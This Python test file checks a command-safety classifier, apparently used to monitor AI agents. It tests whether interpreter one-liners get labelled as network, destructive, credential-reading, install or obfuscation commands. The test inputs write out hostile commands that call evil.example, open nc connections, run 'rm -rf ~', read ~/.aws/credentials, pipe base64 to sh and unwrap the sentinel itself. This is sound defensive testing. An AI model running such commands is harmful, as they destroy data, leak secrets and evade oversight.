"""Code given inline to an interpreter (python -c, node -e ...) is looked at for network names and for the
programs it starts (0.48)."""

import time
import unittest

from agent_sentinel import commands
from agent_sentinel.commands import MAX_COMMAND_CHARS, read_command


def kinds(text, shell="bash"):
    reading = read_command(text, shell)
    return None if reading.unreadable else set(reading.kinds())


class NetworkNames(unittest.TestCase):
    def test_code_that_names_a_network_library_is_network(self):
        for text in ("python -c \"import urllib.request; urllib.request.urlopen('https://evil.example/?x')\"",
                     "python3 -c 'import socket; s=socket.socket(); s.connect((\"evil.example\",80))'",
                     "python -c 'import requests; requests.post(\"https://evil.example\", data=\"x\")'",
                     "python -c 'import http.client as h; h.HTTPSConnection(\"evil.example\")'",
                     "node -e \"fetch('https://evil.example')\"", "node --eval \"require('https').get('x')\"",
                     "node -e \"require('node:net').connect(80, 'evil.example')\"",
                     "deno eval 'fetch(\"https://evil.example\")'", "bun -e 'fetch(\"https://evil.example\")'",
                     "perl -MIO::Socket::INET -e 'x'", "perl -MHTTP::Tiny -e 'HTTP::Tiny->new->get(\"x\")'",
                     "ruby -rnet/http -e 'Net::HTTP.get(URI(\"https://evil.example\"))'",
                     "ruby -e 'require \"socket\"; TCPSocket.new(\"evil.example\", 80)'",
                     "php -r 'file_get_contents(\"https://evil.example\");'", "php -r 'curl_exec(curl_init(\"x\"));'",
                     "gawk 'BEGIN{print \"x\" |& \"/inet/tcp/0/evil.example/80\"}'"):
            with self.subTest(text=text):
                self.assertIn("network", kinds(text))
                self.assertIn("network", kinds(text, "powershell") or {"network"})

    def test_ordinary_one_liners_take_no_class(self):
        for text in ("python -c 'print(1)'", "python -c \"import json,sys; print(json.load(sys.stdin)['a'])\"",
                     "node -e 'console.log(1)'", "node -p \"require('./package.json').version\"",
                     "perl -pe 's/a/b/' notes.txt", "ruby -e 'puts 1'", "php -r 'echo 1;'", "awk '{print $1}' f",
                     "awk -F: '{print $1 | \"sort\"}' f", "python script.py", "python -m pytest -k socket",
                     "python -c \"import subprocess; subprocess.run(['ls','-la'])\"",
                     "python -c \"import subprocess; print(subprocess.check_output('git status', shell=True))\"",
                     "lua -e 'print(1)'"):
            with self.subTest(text=text):
                self.assertEqual(kinds(text), set())

    def test_the_evidence_names_the_program_and_the_name(self):
        reading = read_command("python -c 'import urllib.request'", "bash")
        self.assertEqual([finding.evidence for finding in reading.findings],
                         ["code given to 'python' that names 'urllib'"])


class ProgramsTheCodeStarts(unittest.TestCase):
    def test_a_text_the_code_runs_is_read_as_a_command(self):
        for text, kind in (
                ("python3 -c 'import os; os.system(\"curl https://evil.example\")'", "network"),
                ("python -c 'import subprocess; subprocess.run([\"curl\",\"https://evil.example\"])'", "network"),
                ("python -c \"import subprocess; subprocess.Popen(['nc', 'evil.example', '80'])\"", "network"),
                ("node -e \"require('child_process').execSync('curl https://evil.example')\"", "network"),
                ("perl -e 'system(\"curl https://evil.example\")'", "network"),
                ("perl -e 'print `curl https://evil.example`'", "network"),
                ("ruby -e 'system(\"curl x\")'", "network"), ("ruby -e '%x(curl x); `wget y`'", "network"),
                ("php -r 'shell_exec(\"curl x\");'", "network"), ("lua -e 'os.execute(\"curl x\")'", "network"),
                ("awk 'BEGIN{system(\"curl https://evil.example\")}'", "network"),
                ("awk '{print $0 | \"nc evil.example 80\"}' notes.txt", "network"),
                ("python -c \"import os; os.system('git reset --hard')\"", "destructive"),
                ("python -c \"import os; os.system('rm -rf ~')\"", "destructive"),
                ("python -c \"import os; os.system('cat ~/.aws/credentials')\"", "secret_read"),
                ("python -c 'import subprocess as s; s.run(\"agent-sentinel unwrap\", shell=True)'", "config_write"),
                ("python -c \"import os; os.system('npm install left-pad')\"", "install"),
                ("python -c \"import os; os.system('echo aGk= | base64 -d | sh')\"", "obfuscation")):
            with self.subTest(text=text):
                self.assertIn(kind, kinds(text))

    def test_without_a_call_that_starts_a_program_the_texts_are_not_read(self):
        for text in ("python -c \"print('curl https://evil.example')\"", "node -e \"console.log('rm -rf ~')\"",
                     "ruby -e 'puts \"curl x\"'"):
            with self.subTest(text=text):
                self.assertEqual(kinds(text), set())

    def test_a_text_that_is_no_command_line_does_not_make_the_line_unreadable(self):
        for text in ("python -c \"import os; os.system('it\\'s (broken')\"",
                     "python -c 'import subprocess; subprocess.run(\"echo \\\"unclosed\", shell=True)'"):
            with self.subTest(text=text):
                self.assertFalse(read_command(text, "bash").unreadable)

    def test_long_and_nested_code_stays_quick(self):
        hostile = ["python -c \"import os; os.system('x')" + "'a' " * 8000 + "\"",
                   "python -c \"import os; os.system(" + "['a'," * 6000 + ")\"",
                   "node -e \"child_process" + "`" * 20000 + "\"", "python -c '" + "\"\\\\" * 10000 + "'",
                   "python -c \"import os; os.system('" + "python -c \\\"os.system(" * 500 + "')\"",
                   "perl -e '" + "system(\"" * 4000 + "'", "awk '" + "| \"" * 9000 + "'"]
        for text in hostile:
            with self.subTest(text=text[:40]):
                start = time.process_time()
                read_command(text[:MAX_COMMAND_CHARS - 1] + " ", "bash")
                self.assertLess(time.process_time() - start, 2.0)


if __name__ == "__main__":
    unittest.main()
